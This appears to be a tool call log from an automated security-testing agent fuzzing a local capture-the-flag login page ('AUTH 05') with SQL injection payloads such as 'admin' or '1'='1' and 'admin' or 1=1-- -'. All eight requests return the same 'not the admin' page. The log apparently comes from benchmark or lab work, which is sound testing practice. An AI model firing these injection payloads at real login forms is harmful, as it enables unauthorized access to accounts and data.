# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mrka1kczi49mNdDrUpoXg6G23h

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 2048
max-requests: 10
method: GET
query:
    password: '{{list::row(test|x|x|x|x|x|x)}}'
    username: '{{list::row(test|admin|admin''-- -|admin'' or ''1''=''1|admin'' or 1=1-- -|admin" or "1"="1|admin''||''1''=''1)}}'
redirect-times: 3
runtime_id: dc333397-e59e-43d5-9c15-6e6e3106e3ed
timeout: 10
url: http://127.0.0.1:32964/index.php
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 3173,
      "duration_ms": 7,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php?password=test\u0026username=test",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /index.php?password=test\u0026username=test HTTP/1.1\r\nHost: 127.0.0.1:32964\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 207,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 11 Dec 2026 09:08:53 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3173\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 05\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[type=\"text\"], input[type=\"password\"] {\n            margin: 10px 0; /* Margin for top and bottom */\n            padding: 10px; /* Padding inside the input fields */\n            width: 200px; /* Set width for input fields */\n            border: 1px solid #ddd; /* Subtle border style */\n            border-radius: 5px; /* Rounded corners for the input fields */\n        }\n        button {\n            background-color: #6495ED; /* Cornflower blue background for the button */\n            color: #FFFFFF; /* White text color */\n            padding: 10px 20px; /* Padding inside the button */\n            border: none; /* No border for the button */\n            border-radius: 5px; /* Rounded corners for the button */\n            cursor: pointer; /* Pointer cursor on hover */\n            font-size: 16px; /* Larger text for the button */\n        }\n        button:hover {\n            background-color: #4169E1; /* Slightly darker blue on hover */\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eWelcome to Springfield!\u003c/h1\u003e\n    \u003cform action=\"index.php\" method=\"GET\"\u003e\n        Username: \u003cinput type=\"text\" name=\"username\"\u003e\u003cbr\u003e\n        Password: \u003cinput type=\"password\" name=\"password\"\u003e\u003cbr\u003e\n        \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n    \u003c/form\u003e\n    \u003ccenter\u003e\u003ch3\u003eOh Sorry but...you are not the admin :( \u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-response-2077644433.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 11 Dec 2026 09:08:53 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3173\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 05\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[ty",
      "response_received": true,
      "response_size": 3372,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32964/index.php?password=test\u0026username=test"
    },
    {
      "artifact_error": null,
      "body_size": 3173,
      "duration_ms": 11,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php?password=x\u0026username=admin",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /index.php?password=x\u0026username=admin HTTP/1.1\r\nHost: 127.0.0.1:32964\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 205,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 11 Dec 2026 09:08:53 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3173\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 05\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[type=\"text\"], input[type=\"password\"] {\n            margin: 10px 0; /* Margin for top and bottom */\n            padding: 10px; /* Padding inside the input fields */\n            width: 200px; /* Set width for input fields */\n            border: 1px solid #ddd; /* Subtle border style */\n            border-radius: 5px; /* Rounded corners for the input fields */\n        }\n        button {\n            background-color: #6495ED; /* Cornflower blue background for the button */\n            color: #FFFFFF; /* White text color */\n            padding: 10px 20px; /* Padding inside the button */\n            border: none; /* No border for the button */\n            border-radius: 5px; /* Rounded corners for the button */\n            cursor: pointer; /* Pointer cursor on hover */\n            font-size: 16px; /* Larger text for the button */\n        }\n        button:hover {\n            background-color: #4169E1; /* Slightly darker blue on hover */\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eWelcome to Springfield!\u003c/h1\u003e\n    \u003cform action=\"index.php\" method=\"GET\"\u003e\n        Username: \u003cinput type=\"text\" name=\"username\"\u003e\u003cbr\u003e\n        Password: \u003cinput type=\"password\" name=\"password\"\u003e\u003cbr\u003e\n        \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n    \u003c/form\u003e\n    \u003ccenter\u003e\u003ch3\u003eOh Sorry but...you are not the admin :( \u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-response-841506188.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 11 Dec 2026 09:08:53 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3173\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 05\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[ty",
      "response_received": true,
      "response_size": 3372,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32964/index.php?password=x\u0026username=admin"
    },
    {
      "artifact_error": null,
      "body_size": 3173,
      "duration_ms": 7,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php?password=x\u0026username=admin%27--+-",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /index.php?password=x\u0026username=admin%27--+- HTTP/1.1\r\nHost: 127.0.0.1:32964\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 212,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 11 Dec 2026 09:08:53 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3173\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 05\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[type=\"text\"], input[type=\"password\"] {\n            margin: 10px 0; /* Margin for top and bottom */\n            padding: 10px; /* Padding inside the input fields */\n            width: 200px; /* Set width for input fields */\n            border: 1px solid #ddd; /* Subtle border style */\n            border-radius: 5px; /* Rounded corners for the input fields */\n        }\n        button {\n            background-color: #6495ED; /* Cornflower blue background for the button */\n            color: #FFFFFF; /* White text color */\n            padding: 10px 20px; /* Padding inside the button */\n            border: none; /* No border for the button */\n            border-radius: 5px; /* Rounded corners for the button */\n            cursor: pointer; /* Pointer cursor on hover */\n            font-size: 16px; /* Larger text for the button */\n        }\n        button:hover {\n            background-color: #4169E1; /* Slightly darker blue on hover */\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eWelcome to Springfield!\u003c/h1\u003e\n    \u003cform action=\"index.php\" method=\"GET\"\u003e\n        Username: \u003cinput type=\"text\" name=\"username\"\u003e\u003cbr\u003e\n        Password: \u003cinput type=\"password\" name=\"password\"\u003e\u003cbr\u003e\n        \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n    \u003c/form\u003e\n    \u003ccenter\u003e\u003ch3\u003eOh Sorry but...you are not the admin :( \u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-response-972599813.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 11 Dec 2026 09:08:53 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3173\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 05\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[ty",
      "response_received": true,
      "response_size": 3372,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32964/index.php?password=x\u0026username=admin%27--+-"
    },
    {
      "artifact_error": null,
      "body_size": 3173,
      "duration_ms": 6,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php?password=x\u0026username=admin%27+or+%271%27%3D%271",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /index.php?password=x\u0026username=admin%27+or+%271%27%3D%271 HTTP/1.1\r\nHost: 127.0.0.1:32964\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 226,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 11 Dec 2026 09:08:53 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3173\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 05\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n           

... [truncated 10939 tokens, 82629 bytes and 820 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

      "response_size": 3372,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32964/index.php?password=\u0026username=%271%27%3D%271"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-results-3284915839.txt",
  "request_completed_count": 8,
  "request_count": 8,
  "request_sent_count": 8,
  "response_received_count": 8,
  "status_code_distribution": {
    "200": 8
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 8 requests, concurrent=1 ===
[info] [1/8] http://127.0.0.1:32964/index.php?password=test&username=test -> status=200, body=3173 bytes, duration=7ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/8] http://127.0.0.1:32964/index.php?password=x&username=admin -> status=200, body=3173 bytes, duration=11ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/8] http://127.0.0.1:32964/index.php?password=x&username=admin%27--+- -> status=200, body=3173 bytes, duration=7ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/8] http://127.0.0.1:32964/index.php?password=x&username=admin%27+or+%271%27%3D%271 -> status=200, body=3173 bytes, duration=6ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/8] http://127.0.0.1:32964/index.php?password=x&username=admin%27+or+1%3D1--+- -> status=200, body=3173 bytes, duration=9ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/8] http://127.0.0.1:32964/index.php?password=x&username=admin%22+or+%221%22%3D%221 -> status=200, body=3173 bytes, duration=9ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [7/8] http://127.0.0.1:32964/index.php?password=x&username=admin%27 -> status=200, body=3173 bytes, duration=4ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [8/8] http://127.0.0.1:32964/index.php?password=&username=%271%27%3D%271 -> status=200, body=3173 bytes, duration=7ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-results-3284915839.txt
[info] === Batch Request Summary ===
Total: 8, Sent: 8, Responses: 8, Filtered: 0, Transport errors: 0
Status distribution: map[200:8]

--- Request #1 ---
URL: http://127.0.0.1:32964/index.php?password=test&username=test
Path: /index.php?password=test&username=test
HTTPS: false
Status: 200
Size: 3173 bytes
Duration: 7ms
request #1 packet (preview):
GET /index.php?password=test&username=test HTTP/1.1
Host: 127.0.0.1:32964
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-response-2077644433.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 11 Dec 2026 09:08:53 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3173

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 05</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[ty

--- Request #2 ---
URL: http://127.0.0.1:32964/index.php?password=x&username=admin
Path: /index.php?password=x&username=admin
HTTPS: false
Status: 200
Size: 3173 bytes
Duration: 11ms
request #2 packet (preview):
GET /index.php?password=x&username=admin HTTP/1.1
Host: 127.0.0.1:32964
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-response-841506188.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 11 Dec 2026 09:08:53 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3173

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 05</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[ty

--- Request #3 ---
URL: http://127.0.0.1:32964/index.php?password=x&username=admin%27--+-
Path: /index.php?password=x&username=admin%27--+-
HTTPS: false
Status: 200
Size: 3173 bytes
Duration: 7ms
request #3 packet (preview):
GET /index.php?password=x&username=admin%27--+- HTTP/1.1
Host: 127.0.0.1:32964
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-response-972599813.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 11 Dec 2026 09:08:53 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3173

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 05</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[ty

--- Request #4 ---
URL: http://127.0.0.1:32964/index.php?password=x&username=admin%27+or+%271%27%3D%271
Path: /index.php?password=x&username=admin%27+or+%271%27%3D%271
HTTPS: false
Status: 200
Size: 3173 bytes
Duration: 6ms
request #4 packet (preview):
GET /index.php?password=x&username=admin%27+or+%271%27%3D%271 HTTP/1.1
Host: 127.0.0.1:32964
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


